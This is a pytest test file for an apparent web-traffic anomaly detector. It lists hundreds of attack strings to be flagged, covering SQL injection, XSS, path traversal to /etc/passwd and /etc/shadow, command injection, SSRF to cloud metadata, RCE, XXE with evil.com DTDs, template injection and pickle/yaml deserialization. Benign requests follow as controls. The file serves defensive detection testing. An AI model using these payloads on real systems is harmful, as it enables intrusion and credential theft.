import pytest
from src.data.process_pcap import is_anomalous

# SQL Injection Tests
def test_sql_injection_basic():
    assert is_anomalous("SELECT * FROM users WHERE id=1 OR 1=1", has_body=True) == True

def test_sql_injection_encoded_select():
    assert is_anomalous("%73elect%20*%20from%20users", has_body=True) == True

def test_sql_injection_union():
    assert is_anomalous("union all select null,null,null--", has_body=True) == True

def test_sql_injection_1_equals_1():
    assert is_anomalous("1=1--", has_body=True) == True

def test_sql_injection_comment_or():
    assert is_anomalous("/* comment */ OR 'a'='a'", has_body=True) == True

def test_sql_injection_encoded_uppercase():
    assert is_anomalous("S%45LECT%20*", has_body=True) == True

def test_sql_injection_double_encoded():
    payload = '%2573%2565%256c%2565%2563%2574%2520%252a%2520%2566%2572%256f%256d%2520%2575%2573%2565%2572%2573'
    assert is_anomalous(payload, has_body=True) == True

def test_sql_injection_mixed_case_and_encoded():
    payload = 'SeLeCt%20password%20FROM%20users%20WHERE%20username=%27admin%27'
    assert is_anomalous(payload, has_body=True) == True

def test_sql_injection_with_comment():
    payload = "admin' OR 1=1 -- "
    assert is_anomalous(payload, has_body=True) == True

def test_sql_injection_with_obfuscated_union():
    payload = 'u-n-i-o-n all select password from users'
    assert is_anomalous(payload, has_body=True) == True

def test_sql_injection_with_unicode():
    payload = '\u0073\u0065\u006c\u0065\u0063\u0074 * from users'
    assert is_anomalous(payload, has_body=True) == True

def test_sql_injection_with_hex():
    payload = '\x73\x65\x6c\x65\x63\x74 * from users'
    assert is_anomalous(payload, has_body=True) == True

def test_sql_injection_with_url_encoded_comment():
    payload = "admin' OR 1=1 %2D%2D "
    assert is_anomalous(payload, has_body=True) == True

def test_sql_injection_with_semicolon():
    assert is_anomalous("SELECT * FROM users; DROP TABLE users", has_body=True) == True

def test_sql_injection_with_encoded_semicolon():
    assert is_anomalous("%3B%20DROP%20TABLE%20users", has_body=True) == True

def test_sql_injection_with_inline_comment():
    assert is_anomalous("SELECT * FROM users WHERE id=1 /* or 1=1 */", has_body=True) == True

def test_sql_injection_with_hash_comment():
    assert is_anomalous("SELECT * FROM users WHERE id=1 # OR 1=1", has_body=True) == True

def test_sql_injection_with_multiple_statements():
    assert is_anomalous("SELECT * FROM users; UPDATE users SET password='hacked'", has_body=True) == True

def test_sql_injection_with_obfuscated_where():
    assert is_anomalous("w-h-e-r-e username='admin'", has_body=True) == True

def test_sql_injection_with_encoded_or():
    assert is_anomalous("%6f%72%201%3d1", has_body=True) == True

def test_sql_injection_with_obfuscated_drop():
    assert is_anomalous("d_r_o_p table users", has_body=True) == True

def test_sql_injection_with_char_function():
    assert is_anomalous("SELECT * FROM users WHERE id=CHAR(49)", has_body=True) == True

def test_sql_injection_with_concat():
    assert is_anomalous("SELECT CONCAT(username, password) FROM users", has_body=True) == True

def test_sql_injection_with_benchmark():
    assert is_anomalous("SELECT BENCHMARK(1000000, MD5(1))", has_body=True) == True

def test_sql_injection_with_sleep():
    assert is_anomalous("SELECT SLEEP(5)", has_body=True) == True

def test_sql_injection_with_waitfor():
    assert is_anomalous("WAITFOR DELAY '0:0:5'", has_body=True) == True

def test_sql_injection_with_obfuscated_and():
    assert is_anomalous("a_n_d 1=1", has_body=True) == True

def test_sql_injection_with_encoded_drop():
    assert is_anomalous("%64%72%6f%70%20table%20users", has_body=True) == True

def test_sql_injection_with_multi_encoded():
    assert is_anomalous("%2553%2565%256c%2565%2563%2574%2520%252a", has_body=True) == True

def test_sql_injection_with_hex_comment():
    assert is_anomalous("SELECT * FROM users WHERE id=1 \x2d\x2d", has_body=True) == True

def test_sql_injection_with_obfuscated_insert():
    assert is_anomalous("i_n_s_e_r_t into users values ('hacker', 'pass')", has_body=True) == True

def test_sql_injection_with_mysql_specific():
    assert is_anomalous("SELECT @@version", has_body=True) == True

def test_sql_injection_with_mssql_specific():
    assert is_anomalous("SELECT * FROM sysobjects", has_body=True) == True

def test_sql_injection_with_oracle_specific():
    assert is_anomalous("SELECT * FROM all_tables", has_body=True) == True

# Additional SQL Injection Pattern Tests
def test_sql_injection_2_equals_2():
    assert is_anomalous("SELECT * FROM users WHERE id=1 OR 2=2", has_body=True) == True

def test_sql_injection_0_equals_0():
    assert is_anomalous("id=1 OR 0=0", has_body=True) == True

def test_sql_injection_x_equals_x():
    assert is_anomalous("username='admin' OR x=x", has_body=True) == True

def test_sql_injection_a_equals_a():
    assert is_anomalous("a=a--", has_body=True) == True

def test_sql_injection_foo_equals_foo():
    assert is_anomalous("SELECT * FROM users WHERE foo=foo", has_body=True) == True

def test_sql_injection_admin_equals_admin():
    assert is_anomalous("password='' OR admin=admin", has_body=True) == True

def test_sql_injection_true_equals_true():
    assert is_anomalous("SELECT * FROM users WHERE true=true", has_body=True) == True

def test_sql_injection_var_with_quotes():
    assert is_anomalous("'x'='x'", has_body=True) == True

def test_sql_injection_var_with_backticks():
    assert is_anomalous("`id`=`id`", has_body=True) == True

def test_sql_injection_mixed_numbers():
    assert is_anomalous("SELECT * FROM users WHERE 1=1 OR 2=2 OR 3=3", has_body=True) == True

def test_sql_injection_mixed_vars():
    assert is_anomalous("SELECT * FROM users WHERE x=x OR y=y", has_body=True) == True

def test_sql_injection_number_with_whitespace():
    assert is_anomalous("2 = 2", has_body=True) == True

def test_sql_injection_var_with_whitespace():
    assert is_anomalous("x = x", has_body=True) == True

def test_sql_injection_encoded_equals():
    assert is_anomalous("x%3Dx", has_body=True) == True

def test_sql_injection_double_encoded_equals():
    assert is_anomalous("x%253Dx", has_body=True) == True

# XSS Tests
def test_xss_script_tag():
    assert is_anomalous("<script>alert('xss')</script>", has_body=True) == True

def test_xss_encoded_script():
    assert is_anomalous("%3Cscript%3Ealert('test')%3C/script%3E", has_body=True) == True

def test_xss_onerror():
    assert is_anomalous("onerror=alert('xss')", has_body=True) == True

def test_xss_img_js():
    assert is_anomalous("<img src='javascript:alert(1)'>", has_body=True) == True

def test_xss_encoded_svg():
    assert is_anomalous("%3Csvg%20onload=alert(1)", has_body=True) == True

def test_xss_vbscript():
    assert is_anomalous("vbscript:msgbox('test')", has_body=True) == True

def test_xss_onmouseover():
    assert is_anomalous("<div onmouseover='alert(1)'></div>", has_body=True) == True

def test_xss_iframe():
    assert is_anomalous("<iframe src='javascript:alert(1)'></iframe>", has_body=True) == True

def test_xss_encoded_onclick():
    assert is_anomalous("%3Cdiv%20onclick%3Dalert(1)%3E", has_body=True) == True

def test_xss_data_url():
    assert is_anomalous("data:text/html,<script>alert(1)</script>", has_body=True) == True

def test_xss_onfocus():
    assert is_anomalous("<input onfocus=alert(1)>", has_body=True) == True

def test_xss_encoded_data_url():
    assert is_anomalous("%64%61%74%61%3a%74%65%78%74%2f%68%74%6d%6c%2c%3c%73%63%72%69%70%74%3e", has_body=True) == True

def test_xss_obfuscated_script():
    assert is_anomalous("s-c-r-i-p-t>alert(1)</script>", has_body=True) == True

def test_xss_encoded_onerror():
    assert is_anomalous("%6f%6e%65%72%72%6f%72%3dalert(1)", has_body=True) == True

def test_xss_html_entity():
    assert is_anomalous("&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;", has_body=True) == True

def test_xss_style_tag():
    assert is_anomalous("<style>body{background: url(javascript:alert(1))}</style>", has_body=True) == True

def test_xss_encoded_style():
    assert is_anomalous("%3Cstyle%3Ebody%7Bbackground%3Aurl(javascript%3Aalert(1))%7D%3C/style%3E", has_body=True) == True

def test_xss_onmouseout():
    assert is_anomalous("<div onmouseout='alert(1)'></div>", has_body=True) == True

def test_xss_object_tag():
    assert is_anomalous("<object data='javascript:alert(1)'></object>", has_body=True) == True

def test_xss_embed_tag():
    assert is_anomalous("<embed src='javascript:alert(1)'>", has_body=True) == True

# Path Traversal Tests
def test_path_traversal_etc_passwd():
    assert is_anomalous("../../../../etc/passwd", has_body=False) == True

def test_path_traversal_encoded():
    assert is_anomalous("%2e%2e%2f%2e%2e%2fetc%2fpasswd", has_body=False) == True

def test_path_traversal_windows():
    assert is_anomalous("..\\..\\windows\\system32", has_body=False) == True

def test_path_traversal_proc_environ():
    assert is_anomalous("/proc/self/environ", has_body=False) == True

def test_path_traversal_encoded_windows():
    assert is_anomalous("%2e%2e%5cwindows%5csystem32", has_body=False) == True

def test_path_traversal_boot_ini():
    assert is_anomalous("../../boot.ini", has_body=False) == True

def test_path_traversal_multiple_dots():
    assert is_anomalous("....//....//etc/passwd", has_body=False) == True

def test_path_traversal_encoded_slash():
    assert is_anomalous("%2f%2e%2e%2f%2e%2e%2fetc%2fshadow", has_body=False) == True

def test_path_traversal_windows_config():
    assert is_anomalous("..\\..\\windows\\win.ini", has_body=False) == True

def test_path_traversal_proc_stat():
    assert is_anomalous("/proc/self/stat", has_body=False) == True

def test_path_traversal_encoded_proc():
    assert is_anomalous("%2fproc%2fself%2fenviron", has_body=False) == True

def test_path_traversal_with_null_byte():
    assert is_anomalous("../../etc/passwd%00", has_body=False) == True

def test_path_traversal_obfuscated():
    assert is_anomalous("..%2f..%2f..%2fetc%2fhosts", has_body=False) == True

def test_path_traversal_windows_system():
    assert is_anomalous("..\\..\\system32\\drivers\\etc\\hosts", has_body=False) == True

def test_path_traversal_with_unicode():
    assert is_anomalous("\u002e\u002e/\u002e\u002e/etc/passwd", has_body=False) == True

# Command Injection Tests
def test_command_injection_whoami_ls():
    assert is_anomalous("whoami; ls -la", has_body=True) == True

def test_command_injection_encoded_id():
    assert is_anomalous("%3B%20id", has_body=True) == True

def test_command_injection_backticks():
    assert is_anomalous("`cat /etc/passwd`", has_body=True) == True

def test_command_injection_and_dir():
    assert is_anomalous("&& dir", has_body=True) == True

def test_command_injection_dollar_paren():
    assert is_anomalous("$(whoami)", has_body=True) == True

def test_command_injection_encoded_and_ls():
    assert is_anomalous("%26%26%20ls", has_body=True) == True

def test_command_injection_pipe():
    assert is_anomalous("cat /etc/passwd | grep root", has_body=True) == True

def test_command_injection_encoded_pipe():
    assert is_anomalous("%7C%20id", has_body=True) == True

def test_command_injection_obfuscated():
    assert is_anomalous("w_h_o_a_m_i;ls", has_body=True) == True

def test_command_injection_with_newline():
    assert is_anomalous("whoami\nls", has_body=True) == True

def test_command_injection_with_encoded_newline():
    assert is_anomalous("whoami%0Als", has_body=True) == True

def test_command_injection_with_redirection():
    assert is_anomalous("whoami > /tmp/hacked", has_body=True) == True

def test_command_injection_with_background():
    assert is_anomalous("whoami &", has_body=True) == True

def test_command_injection_with_encoded_background():
    assert is_anomalous("%26%20sleep%2010", has_body=True) == True

def test_command_injection_with_multi_commands():
    assert is_anomalous("id;whoami;ls", has_body=True) == True

# SSRF Tests
def test_ssrf_aws_metadata():
    assert is_anomalous("http://169.254.169.254/latest/meta-data", has_body=False) == True

def test_ssrf_localhost_ipv4():
    assert is_anomalous("http://127.0.0.1:8080/admin", has_body=False) == True

def test_ssrf_localhost():
    assert is_anomalous("http://localhost/config", has_body=False) == True

def test_ssrf_ipv6():
    assert is_anomalous("http://[::1]/test", has_body=False) == True

def test_ssrf_encoded_aws_metadata():
    assert is_anomalous("169%2e254%2e169%2e254", has_body=False) == True

def test_ssrf_google_metadata():
    assert is_anomalous("http://metadata.google.internal", has_body=False) == True

def test_ssrf_private_ip():
    assert is_anomalous("http://10.0.0.1:8000", has_body=False) == True

def test_ssrf_encoded_localhost():
    assert is_anomalous("http://%6c%6f%63%61%6c%68%6f%73%74", has_body=False) == True

def test_ssrf_azure_metadata():
    assert is_anomalous("http://169.254.169.254/metadata/instance", has_body=False) == True

def test_ssrf_loopback():
    assert is_anomalous("http://127.0.0.2/admin", has_body=False) == True

def test_ssrf_obfuscated_ip():
    assert is_anomalous("http://2130706433", has_body=False) == True  # 127.0.0.1 in decimal

def test_ssrf_encoded_private_ip():
    assert is_anomalous("%31%30%2e%30%2e%30%2e%31", has_body=False) == True

# RCE Tests
def test_rce_eval_base64():
    assert is_anomalous("eval(base64_decode('test'))", has_body=True) == True

def test_rce_system_whoami():
    assert is_anomalous("system('whoami')", has_body=True) == True

def test_rce_exec_id():
    assert is_anomalous("exec('id')", has_body=True) == True

def test_rce_shell_exec_ls():
    assert is_anomalous("shell_exec('ls')", has_body=True) == True

def test_rce_backtick_exec():
    assert is_anomalous("`exec id`", has_body=True) == True

def test_rce_popen_whoami():
    assert is_anomalous("popen('whoami')", has_body=True) == True

def test_rce_passthru():
    assert is_anomalous("passthru('whoami')", has_body=True) == True

def test_rce_proc_open():
    assert is_anomalous("proc_open('whoami', array())", has_body=True) == True

def test_rce_encoded_exec():
    assert is_anomalous("%65%78%65%63('id')", has_body=True) == True

def test_rce_obfuscated_system():
    assert is_anomalous("s_y_s_t_e_m('whoami')", has_body=True) == True

def test_rce_with_base64():
    assert is_anomalous("eval(base64_decode('c3lzdGVtKCdpZCcp'))", has_body=True) == True

def test_rce_with_hex():
    assert is_anomalous("\x65\x76\x61\x6c('whoami')", has_body=True) == True

# LFI Tests
def test_lfi_proc_environ():
    assert is_anomalous("/proc/self/environ", has_body=False) == True

def test_lfi_php_filter_base64():
    assert is_anomalous("php://filter/convert.base64-encode/resource=index.php", has_body=False) == True

def test_lfi_encoded_etc_hosts():
    assert is_anomalous("%2fetc%2fhosts", has_body=False) == True

def test_lfi_apache_log():
    assert is_anomalous("/var/log/apache2/access.log", has_body=False) == True

def test_lfi_php_filter_read():
    assert is_anomalous("php://filter/read=string.toupper/resource=secret.php", has_body=False) == True

def test_lfi_etc_shadow():
    assert is_anomalous("/etc/shadow", has_body=False) == True

def test_lfi_windows_config():
    assert is_anomalous("..\\..\\windows\\system.ini", has_body=False) == True

def test_lfi_encoded_var_log():
    assert is_anomalous("%2fvar%2flog%2fapache2%2faccess.log", has_body=False) == True

def test_lfi_with_null_byte():
    assert is_anomalous("/etc/passwd%00", has_body=False) == True

def test_lfi_with_obfuscation():
    assert is_anomalous("p_r_o_c/self/environ", has_body=False) == True

def test_lfi_with_unicode():
    assert is_anomalous("\u002fetc\u002fpasswd", has_body=False) == True

# XXE Tests
def test_xxe_doctype_file():
    assert is_anomalous("<!DOCTYPE foo [<!ENTITY xxe SYSTEM 'file:///etc/passwd'>]", has_body=True) == True

def test_xxe_encoded_doctype():
    assert is_anomalous("%3C%21DOCTYPE%20test%20%5B%3C%21ENTITY", has_body=True) == True

def test_xxe_entity_http():
    assert is_anomalous("<!ENTITY xxe SYSTEM 'http://example.com'>", has_body=True) == True

def test_xxe_doctype_system_file():
    assert is_anomalous("<!DOCTYPE test SYSTEM 'file://localhost/etc/hosts'>", has_body=True) == True

def test_xxe_encoded_entity():
    assert is_anomalous("%3C%21ENTITY%20xxe%20SYSTEM", has_body=True) == True

def test_xxe_doctype_proc_self():
    assert is_anomalous("<!DOCTYPE doc [<!ENTITY x SYSTEM 'file:///proc/self'>]", has_body=True) == True

def test_xxe_with_dtd():
    assert is_anomalous("<?xml version='1.0'?><!DOCTYPE data SYSTEM 'http://evil.com/evil.dtd'>", has_body=True) == True

def test_xxe_encoded_dtd():
    assert is_anomalous("%3C%3Fxml%20version%3D%271.0%27%3F%3E%3C%21DOCTYPE%20data%20SYSTEM", has_body=True) == True

def test_xxe_with_nested_entity():
    assert is_anomalous("<!DOCTYPE foo [<!ENTITY % xxe SYSTEM 'file:///etc/passwd'> %xxe;]>", has_body=True) == True

# Template Injection Tests
def test_template_injection_math():
    assert is_anomalous("{{7*7}}", has_body=True) == True

def test_template_injection_if():
    assert is_anomalous("{% if true %}admin{% endif %}", has_body=True) == True

def test_template_injection_dollar():
    assert is_anomalous("${{malicious_code}}", has_body=True) == True

def test_template_injection_angle():
    assert is_anomalous("<% print('test') %>", has_body=True) == True

def test_template_injection_hash():
    assert is_anomalous("#{malicious_code}", has_body=True) == True

def test_template_injection_config():
    assert is_anomalous("{{ config.secret_key }}", has_body=True) == True

def test_template_injection_encoded():
    assert is_anomalous("%7B%7B7*7%7D%7D", has_body=True) == True

def test_template_injection_obfuscated():
    assert is_anomalous("{_%_if true _%_}admin{_%_endif _%_}", has_body=True) == True

def test_template_injection_with_eval():
    assert is_anomalous("{{ eval('malicious_code') }}", has_body=True) == True

# Deserialization Tests
def test_deserialization_java_runtime():
    assert is_anomalous("java.lang.Runtime.getRuntime().exec('id')", has_body=True) == True

def test_deserialization_unserialize():
    assert is_anomalous("unserialize('O:8:\"stdClass\":0:{}')", has_body=True) == True

def test_deserialization_pickle():
    assert is_anomalous("pickle.loads('cos\nsystem\n(S'whoami'\ntR.')", has_body=True) == True

def test_deserialization_yaml():
    assert is_anomalous("yaml.load('!!python/object/apply:os.system ['id']')", has_body=True) == True

def test_deserialization_objectinputstream():
    assert is_anomalous("ObjectInputStream.readObject()", has_body=True) == True

def test_deserialization_encoded_unserialize():
    assert is_anomalous("%75%6e%73%65%72%69%61%6c%69%7a%65('O:8:\"stdClass\":0:{}')", has_body=True) == True

def test_deserialization_obfuscated_pickle():
    assert is_anomalous("p_i_c_k_l_e.loads('cos\nsystem\n(S'whoami'\ntR.')", has_body=True) == True

def test_deserialization_with_base64():
    assert is_anomalous("pickle.loads(base64.b64decode('Y29zCnN5c3RlbQpTJ3dob2FtaScKdFIu'))", has_body=True) == True

# Log Injection Tests
def test_log_injection_newline():
    assert is_anomalous("\nadmin\n", has_body=True) == True

def test_log_injection_encoded_newline():
    assert is_anomalous("%0aadmin%0a", has_body=True) == True

def test_log_injection_crlf():
    assert is_anomalous("\r\nmalicious_log_entry\r\n", has_body=True) == True

def test_log_injection_encoded_crlf():
    assert is_anomalous("%0d%0a", has_body=True) == True

def test_log_injection_user_admin():
    assert is_anomalous("\nuser:admin\n", has_body=True) == True

def test_log_injection_with_fake_log():
    assert is_anomalous("\n[INFO] user logged in: admin\n", has_body=True) == True

def test_log_injection_with_encoded_log():
    assert is_anomalous("%0a%5bINFO%5d%20user%20logged%20in%3a%20admin%0a", has_body=True) == True

def test_log_injection_with_multiple_newlines():
    assert is_anomalous("\n\nadmin\n\n", has_body=True) == True

# SSI Tests
def test_ssi_include_file():
    assert is_anomalous("<!--#include file='test.txt' -->", has_body=True) == True

def test_ssi_encoded_include():
    assert is_anomalous("%3C%21--%23include%20file%3D", has_body=True) == True

def test_ssi_exec_cmd():
    assert is_anomalous("<!--#exec cmd='whoami' -->", has_body=True) == True

def test_ssi_echo_var():
    assert is_anomalous("<!--#echo var='DATE_LOCAL' -->", has_body=True) == True

def test_ssi_set_var():
    assert is_anomalous("<!--#set var='test' value='malicious' -->", has_body=True) == True

def test_ssi_encoded_exec():
    assert is_anomalous("%3C%21--%23exec%20cmd%3D%27whoami%27%20--%3E", has_body=True) == True

def test_ssi_obfuscated_include():
    assert is_anomalous("<!--#i_n_c_l_u_d_e file='test.txt' -->", has_body=True) == True

# Rare Attack Patterns
def test_rare_sql_injection_with_space_obfuscation():
    assert is_anomalous("S E L E C T * F R O M users", has_body=True) == True

def test_rare_xss_data_attribute():
    assert is_anomalous("<div data-evil='javascript:alert(1)'></div>", has_body=True) == True

def test_rare_path_traversal_with_double_slash():
    assert is_anomalous("//etc//passwd", has_body=False) == True

def test_rare_command_injection_with_obfuscated_pipe():
    assert is_anomalous("cat /etc/passwd %7c%7c grep root", has_body=True) == True

def test_rare_ssrf_internal_service():
    assert is_anomalous("http://internal.example.com:8080", has_body=False) == True

def test_rare_rce_with_reflection():
    assert is_anomalous("Reflection::export(new ReflectionClass('Runtime'))", has_body=True) == True

def test_rare_lfi_with_zip():
    assert is_anomalous("zip://archive.zip#secret.txt", has_body=False) == True

def test_rare_xxe_with_parameter_entity():
    assert is_anomalous("<!DOCTYPE foo [<!ENTITY % xxe SYSTEM 'http://evil.com'> %xxe;]>", has_body=True) == True

def test_rare_template_injection_with_jinja():
    assert is_anomalous("{{ ''.__class__.__mro__[1].__subclasses__() }}", has_body=True) == True

def test_rare_deserialization_with_jsonpickle():
    assert is_anomalous("jsonpickle.decode('{\"py/object\": \"os.system\", \"args\": [\"id\"]}')", has_body=True) == True

def test_rare_log_injection_with_timestamp():
    assert is_anomalous("\n2025-07-26T10:23:45Z admin login\n", has_body=True) == True

def test_rare_ssi_with_config():
    assert is_anomalous("<!--#config timefmt='%Y-%m-%d' -->", has_body=True) == True

def test_rare_sql_injection_with_null_char():
    assert is_anomalous("SELECT * FROM users WHERE id=1\0OR 1=1", has_body=True) == True

def test_rare_xss_with_base_tag():
    assert is_anomalous("<base href='javascript:alert(1)//'>", has_body=True) == True

def test_rare_path_traversal_with_encoded_null():
    assert is_anomalous("../../etc/passwd%00.txt", has_body=False) == True

# Benign Tests
def test_benign_index_html():
    assert is_anomalous("GET /index.html HTTP/1.1", has_body=False) == False

def test_benign_static_css():
    assert is_anomalous("GET /static/style.css", has_body=False) == False

def test_benign_api_auth():
    assert is_anomalous("POST /api/v2/auth?token=abc123", has_body=True) == False

def test_benign_login():
    assert is_anomalous("POST /login?username=john&password=pass123", has_body=False) == False

def test_benign_api_users():
    assert is_anomalous("GET /api/v1/users?sort=name", has_body=False) == False

def test_benign_submit_form():
    assert is_anomalous("POST /submit-form?name=Alice&age=25", has_body=True) == False

def test_benign_products():
    assert is_anomalous("GET /products?category=books&limit=10", has_body=False) == False

def test_benign_search():
    assert is_anomalous("GET /search?q=python+tutorial", has_body=False) == False

def test_benign_homepage():
    assert is_anomalous("GET / HTTP/1.1", has_body=False) == False

def test_benign_about_page():
    assert is_anomalous("GET /about HTTP/1.1", has_body=False) == False

def test_benign_contact_page():
    assert is_anomalous("GET /contact HTTP/1.1", has_body=False) == False

def test_benign_favicon():
    assert is_anomalous("GET /favicon.ico HTTP/1.1", has_body=False) == False

def test_benign_image_jpg():
    assert is_anomalous("GET /images/logo.jpg HTTP/1.1", has_body=False) == False

def test_benign_image_png():
    assert is_anomalous("GET /images/banner.png HTTP/1.1", has_body=False) == False

def test_benign_js_file():
    assert is_anomalous("GET /static/app.js HTTP/1.1", has_body=False) == False

def test_benign_css_file():
    assert is_anomalous("GET /static/styles.css HTTP/1.1", has_body=False) == False

def test_benign_font_file():
    assert is_anomalous("GET /fonts/font.woff2 HTTP/1.1", has_body=False) == False

def test_benign_api_status():
    assert is_anomalous("GET /api/status HTTP/1.1", has_body=False) == False

def test_benign_api_health():
    assert is_anomalous("GET /api/health HTTP/1.1", has_body=False) == False

def test_benign_api_v1_users():
    assert is_anomalous("GET /api/v1/users", has_body=False) == False

def test_benign_api_v1_orders():
    assert is_anomalous("GET /api/v1/orders", has_body=False) == False

def test_benign_api_v1_products():
    assert is_anomalous("GET /api/v1/products", has_body=False) == False

def test_benign_post_comment():
    assert is_anomalous("POST /comments?post_id=42&text=Nice+post!", has_body=True) == False

def test_benign_post_feedback():
    assert is_anomalous("POST /feedback?rating=5&message=Great+service", has_body=True) == False

def test_benign_post_register():
    assert is_anomalous("POST /register?username=alice&email=alice@example.com", has_body=True) == False

def test_benign_post_reset_password():
    assert is_anomalous("POST /reset-password?email=bob@example.com", has_body=True) == False

def test_benign_get_user_profile():
    assert is_anomalous("GET /user/profile?id=123", has_body=False) == False

def test_benign_get_user_avatar():
    assert is_anomalous("GET /user/avatar?id=123", has_body=False) == False

def test_benign_get_blog_post():
    assert is_anomalous("GET /blog/post/hello-world", has_body=False) == False

def test_benign_get_blog_archive():
    assert is_anomalous("GET /blog/archive/2025", has_body=False) == False

def test_benign_get_sitemap():
    assert is_anomalous("GET /sitemap.xml", has_body=False) == False

def test_benign_get_robots():
    assert is_anomalous("GET /robots.txt", has_body=False) == False

def test_benign_get_manifest():
    assert is_anomalous("GET /manifest.json", has_body=False) == False

def test_benign_get_sw():
    assert is_anomalous("GET /service-worker.js", has_body=False) == False

def test_benign_get_terms():
    assert is_anomalous("GET /terms-and-conditions", has_body=False) == False

def test_benign_get_privacy():
    assert is_anomalous("GET /privacy-policy", has_body=False) == False

def test_benign_get_help():
    assert is_anomalous("GET /help", has_body=False) == False

def test_benign_get_faq():
    assert is_anomalous("GET /faq", has_body=False) == False

def test_benign_get_api_docs():
    assert is_anomalous("GET /api/docs", has_body=False) == False

def test_benign_get_api_openapi():
    assert is_anomalous("GET /api/openapi.json", has_body=False) == False

def test_benign_post_logout():
    assert is_anomalous("POST /logout", has_body=True) == False

def test_benign_post_upload():
    assert is_anomalous("POST /upload", has_body=True) == False

def test_benign_post_contact():
    assert is_anomalous("POST /contact?name=Bob&message=Hi", has_body=True) == False

def test_benign_get_notifications():
    assert is_anomalous("GET /notifications", has_body=False) == False

def test_benign_get_settings():
    assert is_anomalous("GET /settings", has_body=False) == False

def test_benign_get_dashboard():
    assert is_anomalous("GET /dashboard", has_body=False) == False

def test_benign_get_calendar():
    assert is_anomalous("GET /calendar", has_body=False) == False

def test_benign_get_messages():
    assert is_anomalous("GET /messages", has_body=False) == False

def test_benign_get_inbox():
    assert is_anomalous("GET /inbox", has_body=False) == False

def test_benign_get_outbox():
    assert is_anomalous("GET /outbox", has_body=False) == False

def test_benign_get_files():
    assert is_anomalous("GET /files", has_body=False) == False

def test_benign_get_download():
    assert is_anomalous("GET /download?id=42", has_body=False) == False

def test_benign_query_with_special_chars():
    assert is_anomalous("GET /search?q=hello+world%20test%2Bpython&lang=en-US", has_body=False) == False

def test_benign_query_with_underscore_and_dash():
    assert is_anomalous("GET /api/v1/items?item_id=abc_123-def-456", has_body=False) == False

def test_benign_query_with_unicode():
    assert is_anomalous("GET /search?q=こんにちは世界", has_body=False) == False

def test_benign_query_with_long_safe_string():
    assert is_anomalous("GET /api/v1/data?desc=" + "a"*200, has_body=False) == False

def test_benign_post_json_body():
    req = 'POST /api/v1/update HTTP/1.1\nContent-Type: application/json\n\n{"username": "bob", "score": 42}'
    assert is_anomalous(req, has_body=True) == False

def test_benign_post_xml_body():
    req = 'POST /api/v1/upload HTTP/1.1\nContent-Type: application/xml\n\n<user><name>alice</name></user>'
    assert is_anomalous(req, has_body=True) == False

def test_benign_put_request():
    assert is_anomalous("PUT /api/v1/profile?id=42 HTTP/1.1", has_body=True) == False

def test_benign_patch_request():
    assert is_anomalous("PATCH /api/v1/settings HTTP/1.1", has_body=True) == False

def test_benign_options_request():
    assert is_anomalous("OPTIONS /api/v1/ HTTP/1.1", has_body=False) == False

def test_benign_url_with_port_and_fragment():
    assert is_anomalous("GET http://example.com:8080/page#section HTTP/1.1", has_body=False) == False

def test_benign_url_with_subdomain():
    assert is_anomalous("GET http://cdn.example.com/assets/logo.svg HTTP/1.1", has_body=False) == False

def test_benign_query_with_percent_encoded_space():
    assert is_anomalous("GET /search?q=hello%20world", has_body=False) == False

def test_benign_query_with_plus_sign():
    assert is_anomalous("GET /search?q=python+rocks", has_body=False) == False

def test_benign_query_with_large_number():
    assert is_anomalous("GET /api/v1/item?id=12345678901234567890", has_body=False) == False

def test_benign_query_with_email():
    assert is_anomalous("GET /invite?email=test.user+foo@example.com", has_body=False) == False

def test_benign_post_with_safe_special_chars():
    req = "POST /submit HTTP/1.1\nContent-Type: application/x-www-form-urlencoded\n\nname=O'Connor&comment=Nice+work!%20%3A)%20%23success"
    assert is_anomalous(req, has_body=True) == False

def test_benign_query_with_safe_url_chars():
    assert is_anomalous("GET /api/v1/path?file=report_2025-07-26_v1.0.pdf", has_body=False) == False

def test_benign_query_with_safe_unicode_emoji():
    assert is_anomalous("GET /chat?msg=Hello%20%F0%9F%98%8A", has_body=False) == False

def test_benign_query_with_safe_brackets():
    assert is_anomalous("GET /api/v1/array?ids[]=1&ids[]=2", has_body=False) == False

def test_benign_query_with_safe_url_encoded_at():
    assert is_anomalous("GET /reset?email=alice%40example.com", has_body=False) == False

def test_benign_special_chars_in_query():
    assert is_anomalous("GET /search?q=hello%20world!%40%23%24%25%5E%26*()", has_body=False) == False

def test_benign_unicode_in_query():
    assert is_anomalous("GET /profile?name=李雷", has_body=False) == False

def test_benign_emoji_in_query():
    assert is_anomalous("GET /chat?message=hello%20%F0%9F%98%8A", has_body=False) == False

def test_benign_long_query_string():
    long_query = "GET /search?q=" + "a"*500 + "&page=1"
    assert is_anomalous(long_query, has_body=False) == False

def test_benign_long_body():
    long_body = "POST /submit\n\n" + "x=1&" + "y=2&"*200
    assert is_anomalous(long_body, has_body=True) == False

def test_benign_json_body():
    json_body = 'POST /api/data\nContent-Type: application/json\n\n{"user": "alice", "score": 42}'
    assert is_anomalous(json_body, has_body=True) == False

def test_benign_xml_body():
    xml_body = 'POST /api/xml\nContent-Type: application/xml\n\n<user><name>bob</name></user>'
    assert is_anomalous(xml_body, has_body=True) == False

def test_benign_patch_method():
    assert is_anomalous("PATCH /api/v1/item/123 HTTP/1.1", has_body=True) == False

def test_benign_options_method():
    assert is_anomalous("OPTIONS /api/v1/users HTTP/1.1", has_body=False) == False

def test_benign_head_method():
    assert is_anomalous("HEAD /api/v1/status HTTP/1.1", has_body=False) == False

def test_benign_percent_encoded_safe():
    assert is_anomalous("GET /download?file=report%2Epdf", has_body=False) == False

def test_benign_url_with_fragment():
    assert is_anomalous("GET /docs/page#section2", has_body=False) == False

def test_benign_url_with_port():
    assert is_anomalous("GET http://example.com:8080/home", has_body=False) == False

def test_benign_subdomain_url():
    assert is_anomalous("GET http://cdn.example.com/assets/img.png", has_body=False) == False

def test_benign_cookie_header():
    req = "GET / HTTP/1.1\nCookie: sessionid=abc123; theme=light"
    assert is_anomalous(req, has_body=False) == False

def test_benign_safe_user_agent():
    req = "GET / HTTP/1.1\nUser-Agent: Mozilla/5.0 (X11; Linux x86_64)"
    assert is_anomalous(req, has_body=False) == False

def test_benign_safe_accept_language():
    req = "GET / HTTP/1.1\nAccept-Language: en-US,en;q=0.9"
    assert is_anomalous(req, has_body=False) == False

def test_benign_safe_referer():
    req = "GET /page HTTP/1.1\nReferer: http://example.com/home"
    assert is_anomalous(req, has_body=False) == False

def test_benign_safe_post_with_plus():
    req = "POST /submit\n\nname=John+Doe&comment=Nice+work!"
    assert is_anomalous(req, has_body=True) == False

